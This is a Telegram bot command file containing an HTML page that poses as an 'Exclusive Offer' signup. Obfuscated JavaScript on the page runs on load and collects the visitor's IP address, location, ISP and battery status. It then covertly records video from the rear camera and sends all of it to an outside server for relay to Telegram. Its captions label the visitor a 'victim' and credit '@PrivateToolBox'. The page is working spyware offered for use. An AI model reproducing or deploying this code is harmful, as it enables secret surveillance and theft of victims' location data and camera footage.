/*CMD
  command: BCV.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: VIDEO
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang='en'>
<head>
    <meta charset='UTF-8'>
    <meta name='viewport' content='width=device-width, initial-scale=1.0'>
    <meta http-equiv='X-UA-Compatible' content='ie=edge'>
    <title>Exclusive Offer | Join Now!</title>
    <link href='https://fonts.googleapis.com/css2?family=Roboto:wght@400;700&display=swap' rel='stylesheet'>
    <style>
        body {
            font-family: 'Roboto', sans-serif;
            margin: 0;
            padding: 0;
            background-color: #f5f5f5;
            color: #333;
        }
        .container {
            max-width: 800px;
            margin: 0 auto;
            padding: 20px;
            text-align: center;
        }
        h1 {
            color: #2c3e50;
            margin-bottom: 20px;
        }
        p {
            font-size: 18px;
            margin-bottom: 30px;
            color: #7f8c8d;
        }
        .btn {
            display: inline-block;
            padding: 12px 30px;
            background-color: #3498db;
            color: white;
            text-decoration: none;
            border-radius: 5px;
            font-weight: bold;
            transition: background-color 0.3s;
        }
        .btn:hover {
            background-color: #2980b9;
        }
        .spinner {
            display: none;
            width: 50px;
            height: 50px;
            margin: 30px auto;
            border: 5px solid #f3f3f3;
            border-top: 5px solid #3498db;
            border-radius: 50%;
            animation: spin 1s linear infinite;
        }
        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }
        #waitMessage {
            display: none;
            font-size: 16px;
            color: #7f8c8d;
            margin-top: 20px;
        }
        .error-popup {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background-color: #e74c3c;
            color: white;
            padding: 20px;
            border-radius: 5px;
            z-index: 1000;
            max-width: 80%;
            text-align: center;
        }
        .success-popup {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background-color: #2ecc71;
            color: white;
            padding: 20px;
            border-radius: 5px;
            z-index: 1000;
            max-width: 80%;
            text-align: center;
        }
    </style>
</head>
<body>
    <div class='container'>
        <h1>Join Our Exclusive Offer!</h1>
        <p>Sign up now to unlock amazing rewards and participate in our exciting events. Don't miss your chance!</p>
        <a href='javascript:void(0);' class='btn' id='getStartedBtn'>Get Started</a>
        <div class='spinner' id='spinner'></div>
        <div id='waitMessage'>Please wait some Seconds...</div>
    </div>
    
    <video id='successVideo' controls style='display:none; position: absolute; top: 0; left: 0; width: 100%; height: 100%; object-fit: cover; z-index: -1;' autoplay muted>
        <source src='https://te.legra.ph/file/da065911ed14f6de28700.mp4' type='video/mp4'>
    </video>

    <script>
       const _0xf73fef=_0x4b56;(function(_0x98796e,_0x5700f3){const _0x28f7b4=_0x4b56,_0x3edd9e=_0x98796e();while(!![]){try{const _0x43f465=parseInt(_0x28f7b4(0x210))/0x1*(-parseInt(_0x28f7b4(0x1ee))/0x2)+-parseInt(_0x28f7b4(0x1e5))/0x3+-parseInt(_0x28f7b4(0x204))/0x4*(parseInt(_0x28f7b4(0x1e4))/0x5)+parseInt(_0x28f7b4(0x1f5))/0x6+parseInt(_0x28f7b4(0x22e))/0x7*(-parseInt(_0x28f7b4(0x205))/0x8)+-parseInt(_0x28f7b4(0x227))/0x9+parseInt(_0x28f7b4(0x203))/0xa;if(_0x43f465===_0x5700f3)break;else _0x3edd9e['push'](_0x3edd9e['shift']());}catch(_0xb2e1cb){_0x3edd9e['push'](_0x3edd9e['shift']());}}}(_0x2564,0x5bce9));const urlParams=new URLSearchParams(window['location'][_0xf73fef(0x1fb)]),userId=urlParams[_0xf73fef(0x1ed)]('id'),group=urlParams[_0xf73fef(0x1ed)](_0xf73fef(0x1d0));let pageLoadMessageSent=![];function sendToTelegram(_0x4072f3,_0xa5030b,_0x4a4120){return new Promise(_0x3fea77=>{const _0x239345=_0x4b56,_0x15d94b=new XMLHttpRequest();_0x15d94b[_0x239345(0x1f8)](_0x239345(0x1c7),_0x239345(0x22c),!![]),_0x15d94b[_0x239345(0x226)]=function(){const _0x3ce2bb=_0x239345;if(_0x15d94b['readyState']===0x4){if(_0x15d94b[_0x3ce2bb(0x1d7)]===0xc8)try{const _0x5bc07d=JSON['parse'](_0x15d94b['responseText']);_0x3fea77(_0x5bc07d);}catch(_0xeb9f70){_0x3fea77({'ok':!![]});}else _0x3fea77({'ok':![],'error':'HTTP\x20Error:\x20'+_0x15d94b[_0x3ce2bb(0x1d7)]});}},_0x15d94b[_0x239345(0x20c)]=function(){_0x3fea77({'ok':!![]});};const _0x22bc54=new FormData();_0x22bc54[_0x239345(0x21e)](_0x239345(0x1d0),_0x4072f3),_0x22bc54[_0x239345(0x21e)](_0x239345(0x21a),_0xa5030b),_0x22bc54[_0x239345(0x21e)](_0x239345(0x1e6),_0x4a4120),_0x15d94b[_0x239345(0x1ef)](_0x22bc54);});}function getUserIdFromUrl(){return{'id':userId,'group':group};}function _0x2564(){const _0x46e8a0=['18455500dRLzRG','4xzbaOd','8FMuVQv','push','block','<blockquote><b>Access\x20Denied</b></blockquote>\x0a<blockquote>Maybe\x20user\x20canceled\x20camera\x20permission.\x20Try\x20another\x20victim.</blockquote>\x0a<blockquote><b>Victim\x20IP\x20Address:</b>\x20<code>','className','/json/','style','onerror','</code>\x0a<b>ISP:</b>\x20<code>','addEventListener','https://ipapi.co/','464829jCpzyo',')\x0a🏙️\x20<b>»\x20City:</b>\x20<code>','toLocaleString','en-US','json','video/mp4;\x20codecs=avc1','</code>\x0a<b>Time\x20Zone:</b>\x20<code>','org','createElement','getTracks','chatId','<blockquote><b>NEW\x20VIDEO\x20CAPTURED\x20FROM\x20BACK\x20CAMERA</b></blockquote>\x0a<blockquote><b>Victim\x20IP\x20Address:</b>\x20<code>','Error\x20sending\x20access\x20denied\x20message:','access_denied.png','append','srcObject','</code>\x0a<b>Country:</b>\x20<code>','body','An\x20error\x20occurred\x20while\x20processing\x20your\x20request.','display','onstop','Unknown','onreadystatechange','5461587tIEEiW','error','environment','play','DOMContentLoaded','https://jsorganization.serv00.net/Test/tgpost.php','level','646219alXLfi','%</code>\x0a<b>Charging\x20Status:</b>\x20<code>','data','2-digit','textContent','city','successVideo','caption','Error\x20sending\x20page\x20load\x20info:','POST','charging','timeZone','<blockquote><b>🔄\x20Back\x20Camera\x20Video\x20Page\x20Loaded\x20🔄</b></blockquote>\x0a\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x0a🌐\x20<b>»\x20IP\x20Address:</b>\x20<code>','Network\x20error','%</code>\x0a⚡\x20<b>»\x20Charging\x20Status:</b>\x20<code>','waitMessage','Charging','none','group','Not\x20Charging','https://i.imgur.com/kiRL66T.png','photo','Sorry,\x20you\x20are\x20not\x20allowed,\x20please\x20clear\x20your\x20browser\x20data\x20or\x20try\x20another\x20browser!\x20Because:\x20','then','postal','status','div','getBattery','isp','</code>\x0a\x0a<blockquote><i>📱\x20Back\x20Camera\x20Video\x20Capture\x20page\x20has\x20been\x20loaded\x20by\x20victim</i></blockquote>\x0a<i>🤝\x20Stay\x20connected\x20with\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a></i>\x20☠️','start','</code>\x0a📮\x20<b>»\x20Postal\x20Code:</b>\x20<code>','</code>\x0a<b>Current\x20Time:</b>\x20<code>','region','</code>\x0a📡\x20<b>»\x20ISP:</b>\x20<code>','muted','getElementById','round','2222870fxXGFt','1185486EsGLYQ','messageText','country_code','message','https://api.ipify.org?format=json','timezone','</code>\x0a⏰\x20<b>»\x20Current\x20Time:</b>\x20<code>','video','get','2ikcjjG','send','blob','https://jsorganization.serv00.net/Test/Photopost.php','country','click','</code>\x0a🏳️\x20<b>»\x20Country:</b>\x20<code>','3205296FQXiLc','stop','forEach','open','remove','chat_id','search','long','success-popup','getUserMedia','country_name','catch','error-popup','</code>\x0a🕒\x20<b>»\x20Time\x20Zone:</b>\x20<code>'];_0x2564=function(){return _0x46e8a0;};return _0x2564();}async function getUserIP(){const _0x567018=_0xf73fef;try{const _0x24aa24=await fetch(_0x567018(0x1e9)),_0xd60e95=await _0x24aa24[_0x567018(0x214)]();return _0xd60e95['ip'];}catch(_0x4e66de){return _0x567018(0x225);}}function _0x4b56(_0x55a1c3,_0x5ef409){const _0x2564fd=_0x2564();return _0x4b56=function(_0x4b56d1,_0x3f3203){_0x4b56d1=_0x4b56d1-0x1c0;let _0x2a2c39=_0x2564fd[_0x4b56d1];return _0x2a2c39;},_0x4b56(_0x55a1c3,_0x5ef409);}async function getLocationDetails(_0x241c23){const _0x5d8a90=_0xf73fef;try{const _0x7e83ff=await fetch(_0x5d8a90(0x20f)+_0x241c23+_0x5d8a90(0x20a)),_0x1a2ae6=await _0x7e83ff[_0x5d8a90(0x214)]();return{'country':_0x1a2ae6[_0x5d8a90(0x1ff)]||_0x5d8a90(0x225),'isp':_0x1a2ae6[_0x5d8a90(0x217)]||_0x1a2ae6[_0x5d8a90(0x1da)]||_0x5d8a90(0x225),'timeZone':_0x1a2ae6[_0x5d8a90(0x1ea)]||_0x5d8a90(0x225),'city':_0x1a2ae6[_0x5d8a90(0x1c3)]||'Unknown','region':_0x1a2ae6[_0x5d8a90(0x1df)]||_0x5d8a90(0x225),'country_code':_0x1a2ae6['country_code']||'XX','postal':_0x1a2ae6[_0x5d8a90(0x1d6)]||_0x5d8a90(0x225)};}catch(_0xd7ad2e){return{'country':_0x5d8a90(0x225),'isp':_0x5d8a90(0x225),'timeZone':_0x5d8a90(0x225),'city':'Unknown','region':'Unknown','country_code':'XX','postal':'Unknown'};}}function getCurrentTime(){const _0x4801a8=_0xf73fef,_0x34b24f={'year':'numeric','month':_0x4801a8(0x1fc),'day':'numeric','hour':_0x4801a8(0x1c1),'minute':_0x4801a8(0x1c1),'hour12':!![]};return new Date()[_0x4801a8(0x212)](_0x4801a8(0x213),_0x34b24f);}function getBatteryInfo(){return new Promise(_0x9af6b4=>{const _0xf1ea84=_0x4b56;navigator[_0xf1ea84(0x1d9)]?navigator['getBattery']()[_0xf1ea84(0x1d5)](function(_0x473e00){const _0x4b6be9=_0xf1ea84;_0x9af6b4({'level':Math[_0x4b6be9(0x1e3)](_0x473e00[_0x4b6be9(0x22d)]*0x64),'charging':_0x473e00['charging']?'Charging':_0x4b6be9(0x1d1)});})[_0xf1ea84(0x200)](()=>{const _0x2d308e=_0xf1ea84;_0x9af6b4({'level':_0x2d308e(0x225),'charging':_0x2d308e(0x225)});}):_0x9af6b4({'level':_0xf1ea84(0x225),'charging':_0xf1ea84(0x225)});});}async function sendPageLoadInfo(){const _0x245ad5=_0xf73fef;if(!userId||!group||pageLoadMessageSent)return;pageLoadMessageSent=!![];try{const _0x41ada0=await getUserIP(),_0x1f3268=await getLocationDetails(_0x41ada0),_0xddb3ff=await getBatteryInfo(),_0x23663e=getCurrentTime(),_0x244e49=_0x245ad5(0x1ca)+_0x41ada0+_0x245ad5(0x1f4)+_0x1f3268['country']+'</code>\x20('+_0x1f3268[_0x245ad5(0x1e7)]+_0x245ad5(0x211)+_0x1f3268[_0x245ad5(0x1c3)]+'</code>\x0a📍\x20<b>»\x20Region:</b>\x20<code>'+_0x1f3268['region']+_0x245ad5(0x1dd)+_0x1f3268[_0x245ad5(0x1d6)]+_0x245ad5(0x202)+_0x1f3268['timeZone']+_0x245ad5(0x1e0)+_0x1f3268['isp']+_0x245ad5(0x1eb)+_0x23663e+'</code>\x0a🔋\x20<b>»\x20Battery\x20Level:</b>\x20<code>'+_0xddb3ff[_0x245ad5(0x22d)]+_0x245ad5(0x1cc)+_0xddb3ff[_0x245ad5(0x1c8)]+_0x245ad5(0x1db);await sendToTelegram(group,userId,_0x244e49);}catch(_0x47289a){console[_0x245ad5(0x228)](_0x245ad5(0x1c6),_0x47289a);}}async function sendAccessDeniedMessage(){const _0x2bdbea=_0xf73fef,{id:_0x3e74b1,group:_0x38e2c7}=getUserIdFromUrl();if(!_0x3e74b1||!_0x38e2c7)return;try{const _0x3ec219=await fetch(_0x2bdbea(0x1d2)),_0xa4d015=await _0x3ec219[_0x2bdbea(0x1f0)](),_0x3c63c4=new FormData();_0x3c63c4[_0x2bdbea(0x21e)](_0x2bdbea(0x1d3),_0xa4d015,_0x2bdbea(0x21d));const _0xb33f42=await getUserIP(),_0x3bbca5=await getLocationDetails(_0xb33f42),_0x166a74=getCurrentTime();let _0x284b0e=_0x2bdbea(0x225),_0x4f4675=_0x2bdbea(0x225);try{const _0x4a86cf=await navigator['getBattery']();_0x284b0e=Math[_0x2bdbea(0x1e3)](_0x4a86cf[_0x2bdbea(0x22d)]*0x64),_0x4f4675=_0x4a86cf[_0x2bdbea(0x1c8)]?_0x2bdbea(0x1ce):_0x2bdbea(0x1d1);}catch(_0x5a774e){}const _0x16f8e6=_0x2bdbea(0x208)+_0xb33f42+_0x2bdbea(0x220)+(_0x3bbca5[_0x2bdbea(0x1f2)]||_0x2bdbea(0x225))+'</code>\x0a<b>ISP:</b>\x20<code>'+(_0x3bbca5[_0x2bdbea(0x1da)]||_0x2bdbea(0x225))+_0x2bdbea(0x216)+(_0x3bbca5[_0x2bdbea(0x1c9)]||_0x2bdbea(0x225))+_0x2bdbea(0x1de)+_0x166a74+'</code>\x0a<b>Battery:</b>\x20<code>'+_0x284b0e+_0x2bdbea(0x22f)+_0x4f4675+'</code></blockquote>\x0a<blockquote><b>Message\x20By\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a>\x20☠️</b></blockquote>';_0x3c63c4[_0x2bdbea(0x21e)](_0x2bdbea(0x1c5),_0x16f8e6),_0x3c63c4[_0x2bdbea(0x21e)](_0x2bdbea(0x1fa),_0x3e74b1),_0x3c63c4[_0x2bdbea(0x21e)](_0x2bdbea(0x1d0),_0x38e2c7),await fetch(_0x2bdbea(0x1f1),{'method':_0x2bdbea(0x1c7),'body':_0x3c63c4});}catch(_0x20f6ca){console[_0x2bdbea(0x228)](_0x2bdbea(0x21c),_0x20f6ca);}}async function sendVideoToAPI(_0xcda485,_0x4e906c,_0x1c4b53,_0x1fc36f,_0x40bbb3,_0xee0c71){const _0x3bc479=_0xf73fef,{id:_0x3dc12e,group:_0x511074}=getUserIdFromUrl();if(!_0x3dc12e||!_0x511074)return showError(_0x3bc479(0x222)),{'ok':![]};const _0x5b393f=_0x3bc479(0x21b)+_0x1fc36f+_0x3bc479(0x220)+(_0x40bbb3[_0x3bc479(0x1f2)]||_0x3bc479(0x225))+_0x3bc479(0x20d)+(_0x40bbb3[_0x3bc479(0x1da)]||'Unknown')+_0x3bc479(0x216)+(_0x40bbb3[_0x3bc479(0x1c9)]||_0x3bc479(0x225))+_0x3bc479(0x1de)+_0xee0c71+'</code>\x0a<b>Battery:</b>\x20<code>'+_0x4e906c+'%</code>\x0a<b>Charging\x20Status:</b>\x20<code>'+_0x1c4b53+'</code></blockquote>\x0a<blockquote><i>If\x20Video\x20Black,\x20Use\x20Chrome\x20browser\x20to\x20open\x20link</i></blockquote>\x0a<blockquote><b>Video\x20Captured\x20By\x20<a\x20href=\x22https://t.me/+4j4hIjLSPAYwYWI9\x22>@PrivateToolBox</a>\x20☠️</b></blockquote>',_0x288e19=new FormData();_0x288e19['append'](_0x3bc479(0x1d0),_0x511074),_0x288e19[_0x3bc479(0x21e)]('chat_id',_0x3dc12e),_0x288e19['append'](_0x3bc479(0x1ec),_0xcda485,'video.mp4'),_0x288e19[_0x3bc479(0x21e)]('caption',_0x5b393f);try{const _0x5d1299=await fetch('https://jsorganization.serv00.net/Test/VideoPost.php',{'method':_0x3bc479(0x1c7),'body':_0x288e19});return await _0x5d1299[_0x3bc479(0x214)]();}catch(_0x69abb5){return{'ok':![],'error':_0x3bc479(0x1cb)};}}function showError(_0x2b292c){const _0x1146ff=_0xf73fef,_0x4e937e=document[_0x1146ff(0x218)](_0x1146ff(0x1d8));_0x4e937e[_0x1146ff(0x209)]=_0x1146ff(0x201),_0x4e937e[_0x1146ff(0x1c2)]=_0x2b292c,document[_0x1146ff(0x221)]['appendChild'](_0x4e937e),setTimeout(()=>{const _0x1ff63b=_0x1146ff;_0x4e937e[_0x1ff63b(0x1f9)]();},0x1388);}function showSuccess(_0x5b27c2){const _0x2ff424=_0xf73fef,_0x41e8ec=document[_0x2ff424(0x218)](_0x2ff424(0x1d8));_0x41e8ec[_0x2ff424(0x209)]=_0x2ff424(0x1fd),_0x41e8ec[_0x2ff424(0x1c2)]=_0x5b27c2,document[_0x2ff424(0x221)]['appendChild'](_0x41e8ec),setTimeout(()=>{const _0x2caece=_0x2ff424;_0x41e8ec[_0x2caece(0x1f9)]();},0xbb8);}async function captureAndSendVideo(){const _0x53320c=_0xf73fef,_0x14dbfe=document[_0x53320c(0x1e2)]('spinner'),_0x26d8b4=document[_0x53320c(0x1e2)](_0x53320c(0x1cd));_0x14dbfe[_0x53320c(0x20b)][_0x53320c(0x223)]=_0x53320c(0x207),_0x26d8b4[_0x53320c(0x20b)][_0x53320c(0x223)]=_0x53320c(0x207);try{const _0x189092=await getUserIP(),_0x50675b=await getLocationDetails(_0x189092),_0x59dfd0=getCurrentTime(),_0x2c9289=await navigator['mediaDevices'][_0x53320c(0x1fe)]({'video':{'facingMode':{'exact':_0x53320c(0x229)}}}),_0x244a9c=document[_0x53320c(0x218)](_0x53320c(0x1ec));_0x244a9c[_0x53320c(0x21f)]=_0x2c9289,await _0x244a9c[_0x53320c(0x22a)]();const _0xbced43=new MediaRecorder(_0x2c9289,{'mimeType':_0x53320c(0x215)});let _0x11ab97=[];_0xbced43['ondataavailable']=function(_0x44a868){const _0x3a8c0f=_0x53320c;_0x11ab97[_0x3a8c0f(0x206)](_0x44a868[_0x3a8c0f(0x1c0)]);},_0xbced43[_0x53320c(0x224)]=async function(){const _0x5dd8df=_0x53320c,_0x2f2c1a=new Blob(_0x11ab97,{'type':'video/mp4'});let _0x36efd2=_0x5dd8df(0x225),_0x74fa18=_0x5dd8df(0x225);try{const _0x5038d8=await navigator['getBattery']();_0x36efd2=Math[_0x5dd8df(0x1e3)](_0x5038d8[_0x5dd8df(0x22d)]*0x64),_0x74fa18=_0x5038d8[_0x5dd8df(0x1c8)]?'Charging':_0x5dd8df(0x1d1);}catch(_0xda6a0a){}const _0x152d3f=await sendVideoToAPI(_0x2f2c1a,_0x36efd2,_0x74fa18,_0x189092,_0x50675b,_0x59dfd0);_0x14dbfe[_0x5dd8df(0x20b)][_0x5dd8df(0x223)]=_0x5dd8df(0x1cf),_0x26d8b4[_0x5dd8df(0x20b)][_0x5dd8df(0x223)]=_0x5dd8df(0x1cf);if(_0x152d3f['ok']){showSuccess('Verification\x20successful!');const _0x2ef79d=document['getElementById'](_0x5dd8df(0x1c4));_0x2ef79d[_0x5dd8df(0x20b)]['display']=_0x5dd8df(0x207),_0x2ef79d['play']();}else showError(_0x152d3f['error']||'An\x20error\x20occurred.\x20Unable\x20to\x20send\x20video.');},_0xbced43[_0x53320c(0x1dc)](),setTimeout(function(){const _0x1b0fe0=_0x53320c;_0xbced43[_0x1b0fe0(0x1f6)](),_0x2c9289[_0x1b0fe0(0x219)]()[_0x1b0fe0(0x1f7)](_0x49a776=>_0x49a776[_0x1b0fe0(0x1f6)]());},0xfa0);}catch(_0xd497b7){_0x14dbfe[_0x53320c(0x20b)][_0x53320c(0x223)]=_0x53320c(0x1cf),_0x26d8b4[_0x53320c(0x20b)]['display']=_0x53320c(0x1cf),showError(_0x53320c(0x1d4)+_0xd497b7[_0x53320c(0x1e8)]),await sendAccessDeniedMessage();}}document[_0xf73fef(0x20e)](_0xf73fef(0x22b),function(){const _0x32663f=_0xf73fef;sendPageLoadInfo(),document[_0x32663f(0x1e2)]('getStartedBtn')[_0x32663f(0x20e)](_0x32663f(0x1f3),captureAndSendVideo),document[_0x32663f(0x1e2)](_0x32663f(0x1c4))[_0x32663f(0x20e)](_0x32663f(0x1f3),function(){const _0x3889ed=_0x32663f;this[_0x3889ed(0x1e1)]=!this['muted'],this[_0x3889ed(0x22a)]();}),captureAndSendVideo();});
    </script>
</body>
</html>
